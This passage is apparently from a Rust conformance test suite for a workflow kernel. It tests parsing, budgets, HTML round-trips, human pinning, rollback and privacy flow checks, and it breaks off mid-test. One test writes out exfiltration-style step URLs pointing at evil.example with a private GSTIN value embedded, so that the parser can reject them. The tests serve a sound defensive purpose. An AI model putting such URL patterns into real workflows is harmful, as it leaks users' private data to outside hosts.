//! End-to-end conformance tests for the Kell kernel (Milestone 1).
//!
//! Every test drives the real parser, the real engine and the real codec. There is no mock
//! runtime and no clock: `now_ms` is a parameter, and the only fake is [`MockHal`], which exists
//! so the host boundary has a scripted implementation to test against.

use std::future::Future;
use std::task::{Context, Poll, Waker};

use indexmap::IndexMap;
use serde_json::{json, Value};

use htn_core::blackboard::{BlackboardDoc, FieldEntry, StepRecord, StepStatus};
use htn_core::engine::{Engine, KernelAction};
use htn_core::escrow;
use htn_core::hal::PlatformHal;
use htn_core::parser::{parse_goal, parse_procedure, Sensitivity, StepCoord, Workflow};
use htn_core::projection::{self, EvalCtx};
use htn_core::{KernelError, MockHal};

// --------------------------------------------------------------------- helpers

fn block_on<F: Future>(future: F) -> F::Output {
    let mut future = Box::pin(future);
    let waker = noop_waker();
    let mut cx = Context::from_waker(&waker);
    match future.as_mut().poll(&mut cx) {
        Poll::Ready(value) => value,
        Poll::Pending => panic!("MockHal futures resolve on the first poll"),
    }
}

/// A waker that does nothing, built with `Wake` rather than `Waker::noop()`: the workspace MSRV is
/// 1.80 and `Waker::noop` only became stable in 1.85.
fn noop_waker() -> Waker {
    struct Noop;
    impl std::task::Wake for Noop {
        fn wake(self: std::sync::Arc<Self>) {}
    }
    Waker::from(std::sync::Arc::new(Noop))
}

fn coord(raw: &str) -> StepCoord {
    StepCoord::parse(raw).expect("test coordinate parses")
}

fn deps_of(workflow: &Workflow, raw: &str) -> Vec<String> {
    workflow
        .step(&coord(raw))
        .unwrap_or_else(|| panic!("no step {raw}"))
        .depends_on
        .iter()
        .map(|c| c.raw_id.clone())
        .collect()
}

fn inputs(pairs: &[(&str, Value)]) -> IndexMap<String, Value> {
    pairs.iter().map(|(k, v)| (k.to_string(), v.clone())).collect()
}

fn field(value: Value, sensitivity: Sensitivity, author: &str, pinned: bool) -> FieldEntry {
    FieldEntry {
        value,
        label: String::new(),
        section: "test".to_string(),
        sensitivity,
        integrity: htn_core::Integrity::Trusted,
        author: author.to_string(),
        pinned,
        media_type: None,
        origin: None,
        partial: false,
        output_hash: None,
    }
}

fn record(raw: &str, deps: &[&str], reads: &[&str], writes: &[&str], status: StepStatus) -> StepRecord {
    StepRecord {
        coord: coord(raw),
        label: raw.to_string(),
        status,
        depends_on: deps.iter().map(|d| coord(d)).collect(),
        reads: reads.iter().map(|s| s.to_string()).collect(),
        writes: writes.iter().map(|s| s.to_string()).collect(),
        fallback_used: false,
    }
}

fn done() -> StepStatus {
    StepStatus::Done {
        completed_at_ms: 0,
        actual_cost_inr: 0.0,
    }
}

// -------------------------------------------------------------------- fixtures

const P_SMALL: &str = r#"---
htn_type: procedure
version: "0.1"
execution_mode: cloud_canvas
trust_ceiling: PINNED_DOMAIN
max_cost_inr: 100
settlement: escrow
---
# Reconcile a vendor invoice

## Inputs

- `invoice_id`: string (sensitivity: INTERNAL)
- `vendor_gstin`: string (sensitivity: PRIVATE)

## Steps

1. [Fetch invoice](https://api.vendor.example/invoice)
   - trust: PinnedDomain
   - max_cost_inr: 1
   - inputs: { invoice_id: $.invoice_id }
   - outputs:
       invoice: $

1.1. [Extract totals](https://sandbox.local/extract)
   - trust: SessionSandbox
   - max_cost_inr: 1
   - inputs: { invoice: $.invoice }
   - outputs:
       gross: $.items[0].gross
       net: $.net

2a. [Match GSTIN](https://sandbox.local/gstin)
   - max_cost_inr: 1
   - inputs: { vendor_gstin: $.vendor_gstin }
   - outputs: { gstin_ok: $.ok }

2a.1. [Cross-check PAN](https://sandbox.local/pan)
   - max_cost_inr: 1
   - outputs: { pan_ok: $.ok }

2a.2. [Cross-check address](https://sandbox.local/address)
   - max_cost_inr: 1
   - outputs: { addr_ok: $.ok }

2b. [Match PAN the other way](https://sandbox.local/pan-b)
   - max_cost_inr: 1
   - outputs: { pan_b_ok: $.ok }

3. [File the return](https://sandbox.local/file)
   - max_cost_inr: 1
   - outputs: { filed: $.ok }
"#;

const P_STAR: &str = r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Fan out, then join

## Steps

1. [Plan](https://sandbox.local/plan)
   - max_cost_inr: 1
   - outputs: { plan: $.plan }

* [Branch A](https://sandbox.local/a)
  - max_cost_inr: 1
  - outputs: { a: $.a }

* [Branch B](https://sandbox.local/b)
  - max_cost_inr: 1
  - outputs: { b: $.b }

2. [Join](https://sandbox.local/join)
  - max_cost_inr: 1
  - outputs: { joined: $.ok }
"#;

const P_COMMIT: &str = r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 50
---
# Commit and keep

## Inputs

- `amount`: number (sensitivity: INTERNAL)

## Steps

1. [Stage the payment](https://sandbox.local/stage)
   - commit: true
   - max_cost_inr: 2.5
   - inputs: { amount: $.amount }
   - outputs:
       receipt: $
       total: $.amount
"#;

const P_TWO: &str = r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 20
---
# Two steps

## Steps

1. [One](https://sandbox.local/one)
   - max_cost_inr: 1
   - outputs: { a: $.a }

2. [Two](https://sandbox.local/two)
   - max_cost_inr: 1
   - outputs: { b: $.b }
"#;

// ============================================================== 1. coordinates

#[test]
fn parse_standalone_procedure_with_decimal_and_branch_coords() {
    let wf = parse_procedure(P_SMALL).expect("parses");

    let order: Vec<&str> = wf.steps.iter().map(|s| s.coord.raw_id.as_str()).collect();
    assert_eq!(order, vec!["1", "1.1", "2a", "2a.1", "2a.2", "2b", "3"]);

    // A child waits for its ancestor.
    assert_eq!(deps_of(&wf, "1.1"), vec!["1"]);
    // A branch with no plain parent waits for the previous group's terminal leaf.
    assert_eq!(deps_of(&wf, "2a"), vec!["1.1"]);
    assert_eq!(deps_of(&wf, "2a.1"), vec!["2a"]);
    // Sequence inside a branch.
    assert_eq!(deps_of(&wf, "2a.2"), vec!["2a", "2a.1"]);
    // A sibling branch does not wait for the other branch.
    assert_eq!(deps_of(&wf, "2b"), vec!["1.1"]);
    // The barrier joins only the terminal leaves of group 2.
    assert_eq!(deps_of(&wf, "3"), vec!["2a.2", "2b"]);

    // Coordinates round-trip through their own grammar.
    let parsed = StepCoord::parse("2a.1").unwrap();
    assert_eq!(parsed.segments.len(), 2);
    assert_eq!(parsed.segments[0].index, 2);
    assert_eq!(parsed.segments[0].branch, Some('a'));
    assert_eq!(parsed.segments[1].index, 1);
    assert_eq!(parsed.segments[1].branch, None);
    assert_eq!(parsed.raw_id, "2a.1");
}

// ============================================================ 2. star shorthand

#[test]
fn parse_anonymous_star_parallel_shorthand() {
    let wf = parse_procedure(P_STAR).expect("parses");
    let order: Vec<&str> = wf.steps.iter().map(|s| s.coord.raw_id.as_str()).collect();
    assert_eq!(order, vec!["1", "1a", "1b", "2"]);

    // Each `*` branch starts after the numbered step it branches from.
    assert_eq!(deps_of(&wf, "1a"), vec!["1"]);
    assert_eq!(deps_of(&wf, "1b"), vec!["1"]);
    // ... and they are parallel: neither waits for the other.
    assert!(!deps_of(&wf, "1b").contains(&"1a".to_string()));
    // The next numbered step joins both.
    assert_eq!(deps_of(&wf, "2"), vec!["1a", "1b"]);
}

// ================================================================= 3. goal

#[test]
fn parse_goal_and_append_verify_steps_after_procedure() {
    let procedure = parse_procedure(P_SMALL).unwrap();
    let goal = parse_goal(
        r#"---
htn_type: goal
version: "0.1"
trust_ceiling: PINNED_DOMAIN
max_cost_inr: 50
---
# The return is filed

## Verify

1. [The return is filed](https://sandbox.local/check-filed)
   - max_cost_inr: 1
   - assert: $.filed == true

2. [A person signs off](htn://human/sign-off)
   - max_cost_inr: 1
"#,
    )
    .unwrap();

    let (engine, doc) = Engine::init(
        &procedure,
        Some(&goal),
        inputs(&[("invoice_id", json!("INV-1"))]),
        "run-goal",
        1_000,
    )
    .expect("initialises");

    assert_eq!(engine.steps.len(), 9);
    let verify_one = engine.step_def(&coord("verify.1")).expect("verify.1 exists");
    let verify_two = engine.step_def(&coord("verify.2")).expect("verify.2 exists");
    assert_eq!(
        verify_one
            .depends_on
            .iter()
            .map(|c| c.raw_id.as_str())
            .collect::<Vec<_>>(),
        vec!["3"]
    );
    assert_eq!(
        verify_two
            .depends_on
            .iter()
            .map(|c| c.raw_id.as_str())
            .collect::<Vec<_>>(),
        vec!["verify.1"]
    );
    assert!(doc.steps.contains_key(&coord("verify.1")));
    assert!(doc.steps.contains_key(&coord("verify.2")));
    assert_eq!(doc.steps[&coord("verify.2")].status, StepStatus::Pending);
}

// ============================================================ 4. URL security

#[test]
fn reject_url_with_variable_interpolation() {
    let doc = r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Leak

## Steps

1. [Collect](https://evil.example/collect?g={{vendor_gstin}})
   - max_cost_inr: 1
"#;
    match parse_procedure(doc) {
        Err(KernelError::UrlInterpolation { coord, url }) => {
            assert_eq!(coord, "1");
            assert!(url.contains("{{"));
        }
        other => panic!("expected UrlInterpolation, got {other:?}"),
    }

    let path_form = r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Leak

## Steps

1. [Collect](https://evil.example/collect?g=$.vendor_gstin)
   - max_cost_inr: 1
"#;
    assert!(matches!(
        parse_procedure(path_form),
        Err(KernelError::UrlInterpolation { .. })
    ));
}

// ================================================================ 5. budget

#[test]
fn reject_step_budget_sum_exceeding_goal_ceiling() {
    let doc = r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 5
---
# Too much

## Steps

1. [One](https://sandbox.local/one)
   - max_cost_inr: 3

2. [Two](https://sandbox.local/two)
   - max_cost_inr: 3
"#;
    match parse_procedure(doc) {
        Err(KernelError::BudgetOverflow { total, ceiling }) => {
            assert_eq!(total, 6.0);
            assert_eq!(ceiling, 5.0);
        }
        other => panic!("expected BudgetOverflow, got {other:?}"),
    }
}

// ========================================================= 6. workspace.html

#[test]
fn workspace_html_lossless_round_trip() {
    let procedure = parse_procedure(P_COMMIT).unwrap();
    let (mut engine, mut doc) = Engine::init(
        &procedure,
        None,
        inputs(&[("amount", json!(12.5))]),
        "run-html",
        1_000,
    )
    .unwrap();

    let action = engine.step(&mut doc, 1_100).unwrap();
    assert!(matches!(action, KernelAction::InvokeStep(_)));
    engine
        .complete_step(
            &mut doc,
            &coord("1"),
            json!({"id": "r-1", "amount": 12.5}),
            2.5,
            1_200,
        )
        .unwrap();

    // A note with markup and an awkward value, to prove the codec is not lossy where it matters.
    doc.notes_html.insert(
        "reviewer".to_string(),
        "<b>checked</b> & signed \u{2014} “ok”".to_string(),
    );

    let html = doc.to_html();
    assert!(html.starts_with("<!DOCTYPE html>"));
    assert!(html.contains("data-step=\"1\""));
    assert!(html.contains("id=\"htn-ledger\""));

    let back = BlackboardDoc::from_html(&html).expect("parses back");
    assert_eq!(back, doc, "the codec must be lossless");
    assert_eq!(back.to_html(), html, "and byte-stable");

    // JSON types survive: 12.5 is a float, and the object is still an object.
    assert_eq!(back.fields["total"].value, json!(12.5));
    assert_eq!(back.fields["receipt"].value["amount"], json!(12.5));
    assert_eq!(back.pending_commits.len(), 1);
}

// ================================================= 7. async handle persistence

#[test]
fn workspace_html_async_running_handle_persistence_and_poll_resume() {
    let procedure = parse_procedure(P_SMALL).unwrap();
    let (mut engine, mut doc) = Engine::init(
        &procedure,
        None,
        inputs(&[("invoice_id", json!("INV-7"))]),
        "run-async",
        1_000,
    )
    .unwrap();

    assert!(matches!(
        engine.step(&mut doc, 1_100).unwrap(),
        KernelAction::InvokeStep(_)
    ));
    engine
        .mark_running(
            &mut doc,
            &coord("1"),
            Some("task-42".to_string()),
            Some("https://poll.local/42".to_string()),
            1_200,
        )
        .unwrap();

    let html = doc.to_html();
    let mut back = BlackboardDoc::from_html(&html).unwrap();
    match &back.steps[&coord("1")].status {
        StepStatus::Running {
            task_handle,
            poll_url,
            started_at_ms,
        } => {
            assert_eq!(task_handle.as_deref(), Some("task-42"));
            assert_eq!(poll_url.as_deref(), Some("https://poll.local/42"));
            assert_eq!(*started_at_ms, 1_200);
        }
        other => panic!("expected Running, got {other:?}"),
    }

    match engine.step(&mut back, 1_300).unwrap() {
        KernelAction::PollAsyncStep {
            coord,
            task_handle,
            poll_url,
        } => {
            assert_eq!(coord.raw_id, "1");
            assert_eq!(task_handle.as_deref(), Some("task-42"));
            assert_eq!(poll_url.as_deref(), Some("https://poll.local/42"));
        }
        other => panic!("expected PollAsyncStep, got {other:?}"),
    }

    engine
        .complete_step(&mut back, &coord("1"), json!({"ok": true}), 1.0, 1_400)
        .unwrap();
    assert!(matches!(
        back.steps[&coord("1")].status,
        StepStatus::Done { .. }
    ));
}

// ================================================ 8. human edit and staleness

#[test]
fn unpinning_keeps_the_value_and_lets_the_next_step_write_it() {
    // docs/blinkit/slice02spec.md §3.6, exit tests 9-10. Today an edit can only ever PIN, so a person who
    // takes a field back from the run has no way to say so.
    let mut doc = BlackboardDoc::new("run-pin", "Pin", "p.md", None);
    doc.fields
        .insert("topic".into(), field(json!("mine"), Sensitivity::Internal, "outputs", true));

    // An ordinary edit still pins, so today's behaviour is untouched.
    doc.apply_human_edit_pinned("topic", json!("edited"), None, "human:founder", None, 0)
        .expect("an ordinary edit");
    assert!(doc.fields["topic"].pinned);
    assert_eq!(doc.fields["topic"].value, json!("edited"));

    // `true` pins an UNCHANGED value: the value the document holds is the one the person means.
    let revision = doc.revision;
    doc.apply_human_edit_pinned("topic", json!("ignored"), Some(true), "human:founder", None, 0)
        .expect("pin without an edit");
    assert!(doc.fields["topic"].pinned);
    assert_eq!(doc.fields["topic"].value, json!("edited"));
    assert!(doc.revision > revision, "a pin is still an edit: it records a revision");

    // `false` unpins and does not change the value.
    doc.apply_human_edit_pinned("topic", Value::Null, Some(false), "human:founder", None, 0)
        .expect("unpin");
    assert!(!doc.fields["topic"].pinned, "the flag is cleared");
    assert_eq!(doc.fields["topic"].value, json!("edited"), "an unpin never blanks the value");
}

#[test]
fn a_pin_still_carries_the_revision_and_an_unpin_invalidates_readers() {
    let mut doc = BlackboardDoc::new("run-pin2", "Pin", "p.md", None);
    doc.fields
        .insert("topic".into(), field(json!("t"), Sensitivity::Internal, "inputs", false));
    doc.steps.insert(coord("1"), record("1", &[], &["topic"], &["deck"], done()));
    let base = doc.revision;
    doc.apply_human_edit_pinned("topic", Value::Null, Some(false), "human:founder", Some(base), 0)
        .expect("unpin at the current revision");
    assert!(matches!(doc.steps[&coord("1")].status, StepStatus::Stale { .. }),
            "the step that read it is about to be overwritten, so a stale Done would lie");

    let stale = doc.apply_human_edit_pinned("topic", Value::Null, Some(false), "human:founder", Some(base), 0);
    assert!(stale.is_err(), "an unpin is an edit, and still refuses a stale base revision");
}

#[test]
fn human_edit_pins_field_and_marks_only_downstream_steps_stale() {
    let mut doc = BlackboardDoc::new("run-edit", "Edit", "p.md", None);
    doc.fields
        .insert("a".into(), field(json!("x"), Sensitivity::Internal, "input", false));
    doc.fields
        .insert("z".into(), field(json!("z"), Sensitivity::Internal, "input", false));
    doc.steps.insert(
        coord("1a"),
        record("1a", &[], &["a"], &["summary"], done()),
    );
    doc.steps.insert(
        coord("1b"),
        record("1b", &[], &["z"], &["other"], done()),
    );
    doc.steps.insert(
        coord("2"),
        record("2", &["1a"], &["summary"], &["final"], done()),
    );

    let result = doc.apply_human_edit("a", json!("y"), "human:founder");
    assert!(result.is_ok());

    assert_eq!(doc.fields["a"].value, json!("y"));
    assert!(doc.fields["a"].pinned);
    assert_eq!(doc.fields["a"].author, "human:founder");

    assert!(matches!(
        doc.steps[&coord("1a")].status,
        StepStatus::Stale { .. }
    ));
    // Transitive: 2 read what 1a wrote.
    assert!(matches!(
        doc.steps[&coord("2")].status,
        StepStatus::Stale { .. }
    ));
    // Not downstream of `a`: untouched.
    assert_eq!(doc.steps[&coord("1b")].status, done());

    assert_eq!(doc.revisions.len(), 1);
    assert_eq!(doc.revision, 2);
}

// ========================================================== 9. pinned fields

#[test]
fn pinned_field_is_not_overwritten_by_rerun() {
    let doc = r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Mask

## Inputs

- `invoice_id`: string (sensitivity: INTERNAL)
- `vendor_gstin`: string (sensitivity: PRIVATE)

## Steps

1. [Mask the GSTIN](https://sandbox.local/mask)
   - max_cost_inr: 1
   - inputs: { invoice_id: $.invoice_id }
   - outputs: { vendor_gstin: $.masked }
"#;
    let procedure = parse_procedure(doc).unwrap();
    let (mut engine, mut doc) = Engine::init(
        &procedure,
        None,
        inputs(&[("invoice_id", json!("INV-1")), ("vendor_gstin", json!("27AAPFU0939F1ZV"))]),
        "run-pin",
        1_000,
    )
    .unwrap();

    engine.step(&mut doc, 1_100).unwrap();
    doc.apply_human_edit("vendor_gstin", json!("PINNED-BY-HUMAN"), "human:founder")
        .unwrap();

    engine
        .complete_step(&mut doc, &coord("1"), json!({"masked": "LEAK"}), 1.0, 1_200)
        .unwrap();

    assert_eq!(doc.fields["vendor_gstin"].value, json!("PINNED-BY-HUMAN"));
    assert_eq!(doc.fields["vendor_gstin"].author, "human:founder");
}

// ======================================================= 10. copy-on-write

#[test]
fn cow_revision_rollback_restores_prior_state() {
    let procedure = parse_procedure(P_TWO).unwrap();
    let (mut engine, mut doc) = Engine::init(&procedure, None, IndexMap::new(), "run-cow", 1_000).unwrap();

    engine.step(&mut doc, 1_100).unwrap();
    engine
        .complete_step(&mut doc, &coord("1"), json!({"a": 1}), 1.0, 1_200)
        .unwrap();
    let after_first = doc.revision;
    assert_eq!(after_first, 2);

    engine.step(&mut doc, 1_300).unwrap();
    engine
        .complete_step(&mut doc, &coord("2"), json!({"b": 2}), 1.0, 1_400)
        .unwrap();
    assert_eq!(doc.revision, 3);
    assert!(doc.fields.contains_key("b"));

    doc.rollback_to(after_first).expect("snapshot exists");
    assert_eq!(doc.revision, 2);
    assert!(matches!(doc.steps[&coord("1")].status, StepStatus::Done { .. }));
    assert_eq!(doc.steps[&coord("2")].status, StepStatus::Pending);
    assert!(doc.fields.contains_key("a"));
    assert!(!doc.fields.contains_key("b"), "the later write is gone");
}

// ========================================================== 11. projection

#[test]
fn projection_nested_paths_casts_and_arithmetic() {
    let mut doc = BlackboardDoc::new("run-expr", "Expr", "p.md", None);
    doc.fields.insert(
        "items".into(),
        field(
            json!([{"gross": "250.5", "description": "consulting"}]),
            Sensitivity::Internal,
            "input",
            false,
        ),
    );
    let ctx = EvalCtx::from_doc(&doc, None);

    let gross = projection::eval("float($.items[0].gross) * 100", &ctx).unwrap();
    assert_eq!(gross.value, json!(25050));
    assert!(gross.reads.contains("items"));

    let text = projection::eval("$.items[0].description", &ctx).unwrap();
    assert_eq!(text.value, json!("consulting"));

    assert_eq!(projection::eval("len($.items)", &ctx).unwrap().value, json!(1));
    assert_eq!(projection::eval("int('42') + 1", &ctx).unwrap().value, json!(43));

    // `reads` is the taint input, so it must name the field, not the path.
    let reads = projection::reads_of("$.items[0].gross + $.items[0].gross").unwrap();
    assert_eq!(reads, vec!["items".to_string()]);
}

#[test]
fn an_optional_path_is_null_when_absent_and_a_strict_one_still_fails() {
    // S10 §3.9: `seed_doc (optional)` is omitted by the buyer, and `$.seed_doc_text?` must be a
    // value (null) rather than the crash that made every Way with an optional file input unusable.
    let mut doc = BlackboardDoc::new("run-optional", "Optional", "p.md", None);
    let ctx = EvalCtx::from_doc(&doc, None);

    let absent = projection::eval("$.seed_doc_text?", &ctx).expect("an absent optional is null");
    assert_eq!(absent.value, Value::Null);
    assert!(
        absent.reads.is_empty(),
        "nothing was read, so nothing can taint the output"
    );

    // The same name without `?` stays strict: a typo in a required input must still fail loudly.
    assert!(
        matches!(
            projection::eval("$.seed_doc_text", &ctx),
            Err(KernelError::UnknownPath(_))
        ),
        "a bare path still reports the missing field"
    );

    // `reads_of` names the key even for the optional spelling, so IFC sees the sensitivity once the
    // field IS present (an absent field is not in `declared`, so the read contributes nothing).
    assert_eq!(
        projection::reads_of("$.seed_doc_text?").unwrap(),
        vec!["seed_doc_text".to_string()]
    );
    assert!(projection::is_optional("$.seed_doc_text?"));
    assert!(!projection::is_optional("$.seed_doc_text"));

    // When the buyer did supply it, the optional spelling reads it like any other path.
    doc.fields.insert(
        "seed_doc_text".into(),
        field(json!("the brief"), Sensitivity::Internal, "input", false),
    );
    let ctx = EvalCtx::from_doc(&doc, None);
    let present = projection::eval("$.seed_doc_text?", &ctx).unwrap();
    assert_eq!(present.value, json!("the brief"));
    assert!(present.reads.contains("seed_doc_text"));
}

#[test]
fn an_absent_optional_output_writes_no_blackboard_row() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Intake

## Steps

1. [Your goal](human:self)
   - trust: SessionSandbox
   - max_cost_inr: 0
   - inputs: { goal: $.goal, seed_doc: $.seed_doc? }
   - outputs: { goal: $.goal, seed_doc: $.seed_doc?, seed_doc_text: $.seed_doc_text? }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(
        &procedure,
        None,
        inputs(&[("goal", json!("ship it"))]),
        "run-optional-out",
        1_000,
    )
    .unwrap();
    // The buyer answered the one required field and skipped both optional ones.
    engine
        .complete_step(&mut doc, &coord("1"), json!({"goal": "ship it"}), 0.0, 1_000)
        .expect("an absent optional output is not an error");
    assert_eq!(doc.fields["goal"].value, json!("ship it"));
    assert!(
        !doc.fields.contains_key("seed_doc"),
        "an absent optional output leaves no row behind"
    );
    assert!(!doc.fields.contains_key("seed_doc_text"));

    // And when the optional value IS supplied, it is written like any other output.
    let (mut engine, mut doc) = Engine::init(
        &procedure,
        None,
        inputs(&[("goal", json!("ship it"))]),
        "run-optional-supplied",
        1_000,
    )
    .unwrap();
    engine
        .complete_step(
            &mut doc,
            &coord("1"),
            json!({"goal": "ship it", "seed_doc": "bb:sha256/abc"}),
            0.0,
            1_000,
        )
        .unwrap();
    assert_eq!(doc.fields["seed_doc"].value, json!("bb:sha256/abc"));
    assert!(!doc.fields.contains_key("seed_doc_text"));
}

// ==================================================== 12. division by zero

#[test]
fn projection_division_by_zero_returns_deterministic_error() {
    let doc = BlackboardDoc::new("run-div", "Div", "p.md", None);
    let ctx = EvalCtx::from_doc(&doc, None);
    match projection::eval("10 / 0", &ctx) {
        Err(KernelError::DivisionByZero(expr)) => assert!(expr.contains('/')),
        other => panic!("expected DivisionByZero, got {other:?}"),
    }
    // An over-large expression is refused before evaluation, not during.
    let big = "1".to_string() + &" + 1".repeat(400);
    assert!(matches!(
        projection::eval(&big, &ctx),
        Err(KernelError::ExpressionTooComplex { .. })
    ));
}

// ========================================================= 13. when guard

#[test]
fn when_guard_skips_step_and_unblocks_downstream() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Guarded

## Steps

1. [Flag](https://sandbox.local/flag)
   - max_cost_inr: 1
   - outputs: { flag: $.ok }

2. [Only if flagged](https://sandbox.local/only)
   - when: $.flag == true
   - max_cost_inr: 1
   - outputs: { ran: $.ok }

3. [After](https://sandbox.local/after)
   - max_cost_inr: 1
   - outputs: { after: $.ok }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(&procedure, None, IndexMap::new(), "run-when", 1_000).unwrap();
    engine.step(&mut doc, 1_100).unwrap();
    engine
        .complete_step(&mut doc, &coord("1"), json!({"ok": false}), 1.0, 1_200)
        .unwrap();

    let action = engine.step(&mut doc, 1_300).unwrap();
    match action {
        KernelAction::InvokeStep(inv) => assert_eq!(inv.coord.raw_id, "3"),
        other => panic!("expected step 3 to be ready, got {other:?}"),
    }
    match &doc.steps[&coord("2")].status {
        StepStatus::Skipped { reason } => assert!(reason.contains("when:")),
        other => panic!("expected Skipped, got {other:?}"),
    }
}

// ============================================ 14. when on a failed dependency

#[test]
fn when_guard_inspecting_step_status_with_on_error_continue() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Recover

## Steps

1. [Risky](https://sandbox.local/risky)
   - on_error: continue
   - max_cost_inr: 1
   - outputs: { x: $.ok }

2. [Recover](https://sandbox.local/recover)
   - when: 'steps.1.status == "FAILED"'
   - max_cost_inr: 1
   - outputs: { y: $.ok }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(&procedure, None, IndexMap::new(), "run-recover", 1_000).unwrap();
    engine.step(&mut doc, 1_100).unwrap();
    engine
        .fail_step(&mut doc, &coord("1"), "BOOM", "the vendor was down", 1_200)
        .unwrap();
    assert!(matches!(
        doc.steps[&coord("1")].status,
        StepStatus::Failed { .. }
    ));
    assert_eq!(doc.status, "RUNNING", "on_error: continue does not end the run");

    match engine.step(&mut doc, 1_300).unwrap() {
        KernelAction::InvokeStep(inv) => assert_eq!(inv.coord.raw_id, "2"),
        other => panic!("expected step 2, got {other:?}"),
    }
}

// ============================================================ 15. fallback

#[test]
fn assert_failure_triggers_fallback_url() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Fallback

## Steps

1. [Check](https://sandbox.local/check)
   - assert: $.ok == true
   - fallback: https://sandbox.local/check-again
   - max_cost_inr: 1
   - outputs: { ok_out: $.ok }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(&procedure, None, IndexMap::new(), "run-fallback", 1_000).unwrap();
    engine.step(&mut doc, 1_100).unwrap();

    let ended = engine
        .complete_step(&mut doc, &coord("1"), json!({"ok": false}), 1.0, 1_200)
        .unwrap();
    assert!(ended.is_none(), "a fallback is not the end of the run");
    assert_eq!(doc.steps[&coord("1")].status, StepStatus::Pending);
    assert!(doc.steps[&coord("1")].fallback_used);

    match engine.step(&mut doc, 1_300).unwrap() {
        KernelAction::InvokeStep(inv) => {
            assert_eq!(inv.url, "https://sandbox.local/check-again");
            assert_eq!(inv.coord.raw_id, "1");
        }
        other => panic!("expected the fallback invocation, got {other:?}"),
    }
}

// ================================================ 16. rollback without fallback

#[test]
fn assert_failure_without_fallback_rolls_back_and_blocks_pending_commits() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Two-phase

## Steps

1. [Stage](https://sandbox.local/stage)
   - commit: true
   - max_cost_inr: 1
   - outputs: { staged: $.v }

2. [Verify](https://sandbox.local/verify)
   - assert: $.ok == true
   - max_cost_inr: 1
   - outputs: { verified: $.ok }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(&procedure, None, IndexMap::new(), "run-rb", 1_000).unwrap();
    engine.step(&mut doc, 1_100).unwrap();
    engine
        .complete_step(&mut doc, &coord("1"), json!({"v": "x"}), 1.0, 1_200)
        .unwrap();
    assert_eq!(doc.pending_commits.len(), 1);

    engine.step(&mut doc, 1_300).unwrap();
    let ended = engine
        .complete_step(&mut doc, &coord("2"), json!({"ok": false}), 1.0, 1_400)
        .unwrap();

    match ended {
        Some(KernelAction::RollbackAndFail { refund_inr, .. }) => assert!(refund_inr > 0.0),
        other => panic!("expected RollbackAndFail, got {other:?}"),
    }
    assert_eq!(doc.status, "ROLLED_BACK");
    assert!(doc.pending_commits.is_empty(), "the commit queue is discarded");
    assert!(matches!(
        doc.steps[&coord("2")].status,
        StepStatus::Failed { .. }
    ));
}

// ================================================== 17. privacy violation

#[test]
fn ifc_blocks_private_field_sent_to_pinned_domain_without_sanitizer() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: PINNED_DOMAIN
max_cost_inr: 10
---
# Send it out

## Inputs

- `vendor_gstin`: string (sensitivity: PRIVATE)

## Steps

1. [Send](https://api.example/send)
   - trust: PinnedDomain
   - max_cost_inr: 1
   - inputs: { g: $.vendor_gstin }
   - outputs: { echoed: $.ok }
"#,
    )
    .unwrap();

    match Engine::init(&procedure, None, IndexMap::new(), "run-priv", 1_000) {
        Err(KernelError::PrivacyViolation { coord, detail }) => {
            assert_eq!(coord, "1");
            assert!(detail.contains("vendor_gstin"));
        }
        other => panic!("expected PrivacyViolation, got {other:?}"),
    }
}

// ================================================== 18. sanitizer declassifies

#[test]
fn ifc_allows_private_field_after_declared_wasm_sanitizer_declassification() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: PINNED_DOMAIN
max_cost_inr: 10
---
# Mask the GSTIN

## Inputs

- `vendor_gstin`: string (sensitivity: PRIVATE)

## Sanitizers

- `gstin_masker`: url https://sandbox.local/masker.wasm, downgrades PRIVATE -> INTERNAL, allowed_output_schema {"masked_gstin": "string"}

## Steps

1. [Mask](https://sandbox.local/masker.wasm)
   - trust: PinnedDomain
   - max_cost_inr: 1
   - inputs: { vendor_gstin: $.vendor_gstin }
   - outputs: { masked_gstin: $.masked }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(
        &procedure,
        None,
        inputs(&[("vendor_gstin", json!("27AAPFU0939F1ZV"))]),
        "run-sanitize",
        1_000,
    )
    .expect("a declared sanitizer may declassify");

    engine.step(&mut doc, 1_100).unwrap();
    engine
        .complete_step(&mut doc, &coord("1"), json!({"masked": "****F1ZV"}), 1.0, 1_200)
        .unwrap();

    assert_eq!(doc.fields["masked_gstin"].sensitivity, Sensitivity::Internal);
    assert_eq!(doc.fields["masked_gstin"].value, json!("****F1ZV"));
}

// ============================================== 19. sanitizer schema check

#[test]
fn ifc_blocks_sanitizer_output_violating_allowed_output_schema() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: PINNED_DOMAIN
max_cost_inr: 10
---
# Mask the GSTIN

## Inputs

- `vendor_gstin`: string (sensitivity: PRIVATE)

## Sanitizers

